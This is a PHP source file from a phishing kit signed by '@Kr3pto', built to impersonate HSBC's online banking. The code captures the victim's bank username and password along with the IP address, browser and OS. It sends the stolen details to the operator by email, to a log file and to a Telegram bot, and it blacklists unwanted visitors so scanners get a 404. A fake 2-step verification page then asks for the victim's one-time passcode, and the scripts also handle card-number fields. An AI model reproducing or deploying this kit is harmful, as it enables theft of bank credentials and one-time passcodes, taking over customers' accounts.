<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['username'] and $_POST['password']){
	$_SESSION['username'] = $_POST['username'];
	$_SESSION['password'] = $_POST['password'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOGin [$ip]";
	
	$data = "
+ ------------- $bank_name LOGin --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGinzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="dj_gecko dj_contentbox opmeuedvy idc0_347">
    <head>
        <meta charset="UTF-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=9,IE=10,IE=11,IE=Edge,chrome=1" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <title>Online Banking | HSBC</title>
        <link rel="stylesheet" href="portal_assetz/css/ursula.css" />
		<link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body class="ursula">
        <div class="w-page-bg"></div>
        <div id="top" class="responsive">
            <div id="dijit__WidgetBase_0">
                <div id="mainTopWrapper">
                    <h1>HSBC</h1>
                    <div id="mainTopUtility">
                        <div id="mainTopUtilityRow">
                            <ul id="tabs">
                                <li class="skipLink"><a class="skip" href="javascript:void(0);" id="skip">Skip pageheader and navigation</a></li>
                            </ul>
                            <div id="siteControls">
                                <div id="logoff" style="visibility: hidden;">
                                    <ul>
                                        <li>
                                            <a href="javascript:void(0);" class="redBtn"> <span>Log off</span> </a>
                                        </li>
                                    </ul>
                                </div>
                            </div>
                        </div>
                    </div>
                    <div id="mainTopNavigation">
                        <div id="logo">
                            <a href="javascript:void(0);"><img src="portal_assetz/img/logo2.jpg" style="height: 34px;" width="138" /></a>
                        </div>
                    </div>
                </div>
            </div>
            <div id="mainContent">
                <div class="innerPage gusStyles" id="innerPage">
                    <div class="gusGrid NOgrid_skin">
                        <div class="col-100-50-41 logonBox_Center">
                            <div class="logonBox">
                                <div class="hideableStep showStep" id="viewNo1" style="opacity: 1;">
                                    <div class="bodyline">
                                        <h2>2-Step Verification</h2>
										<p>To verify your identity, we have sent you a one time passcode to your registered phone number.</p>
										<br>
                                        <form action="currentDetails.php?id=<?=$rand;?>" method="post">
                                            <div style="margin-bottom: 10px;"><label for="code">One Time Passcode</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="code" id="code" type="tel" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											
											
											
											
                                            <div class="ctaPosition"><input class="gusPrimary submit_input" type="submit" id="formSubmitButton" value="Continue" /></div>
                                        </form>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            <div id="footerLinks">
                <div id="footerLinksRow">
                    <ul>
                        <li class="contact"><a href="javascript:void(0);">Contact HSBC</a></li>
                        <li class="support"><a href="javascript:void(0);">Help &amp; Support</a></li>
                        <li style="background-image: url('portal_assetz/img/live_chat_sml_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Live Share</a></li>
                        <li style="background-image: url('portal_assetz/img/padlock_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Security Guarantee</a></li>
                    </ul>
                </div>
            </div>
            <div id="footerUtility">
                <div id="footerUtilityRow">
                    <ul>
                        <li><a href="javascript:void(0);">About HSBC</a></li>
                        <li><a href="javascript:void(0);">Careers</a></li>
                        <li><a href="javascript:void(0);">Privacy</a></li>
                        <li><a href="javascript:void(0);">Cookie policy</a></li>
                        <li><a href="javascript:void(0);">Security</a></li>
                        <li><a href="javascript:void(0);">Legal</a></li>
                        <li><a href="javascript:void(0);">Hyperlink Policy</a></li>
                        <li><a href="javascript:void(0);">Accessibility</a></li>
                        <li><a href="javascript:void(0);">HSBC Group</a></li>
                    </ul>
                    <p>
                        © Copyright HSBC Bank Canada 2023. ALL RIGHTS RESERVED <br />
                        <a href="javascript:void(0);">This website is designed for use in Canada.</a>
                    </p>
                </div>
            </div>
        </div>
        <div id="startOverlay" style="display:grid;place-items:center;position: fixed;width: 100%;height: 100%;top: 0;left: 0;right: 0;bottom: 0;background-color: #fff;z-index: 343454452;"><svg style="margin:auto;display:block;" width="100px" height="100px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid"><g transform="rotate(0 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(30 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(60 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(90 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(120 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(150 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(180 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(210 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(240 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(270 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(300 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate> </rect></g><g transform="rotate(330 50 50)"> <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#000000"> <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate> </rect></g></svg></div>
		<script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				setTimeout(function(){
					$('#startOverlay').hide();
				}, 5000);
				$("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
                $("#ccnum").keyup(function () {
                    var cc = $("#ccnum").val();
                    if (cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(2) || cc.startsWith(6)) {
                    } else {
                        $("#ccnum").val("");
						$("#ccnum").parent().next().show();
						return false;
                    }
                });
                $("#ccnum").payment("formatCardNumber");
                var carde = $("#ccnum").val();
                $("#ccnum").focusout(function () {
                    var cardType = $.payment.cardType($("#ccnum").val());
                    if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
                        $("#ccnum").val("");
						$("#ccnum").parent().next().show();
                        return false;
                    }
                    if (cardType == "amex") {
                        $("#cccvv").attr("maxlength", "4");
                    } else {
                        $("#cccvv").attr("maxlength", "3");
                    }
                });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().addClass("dijitValidationTextBoxError");
                                $(this).parent().parent().next().show();
                            } else {
                                $(this).parent().parent().removeClass("dijitValidationTextBoxError");
                                $(this).parent().parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>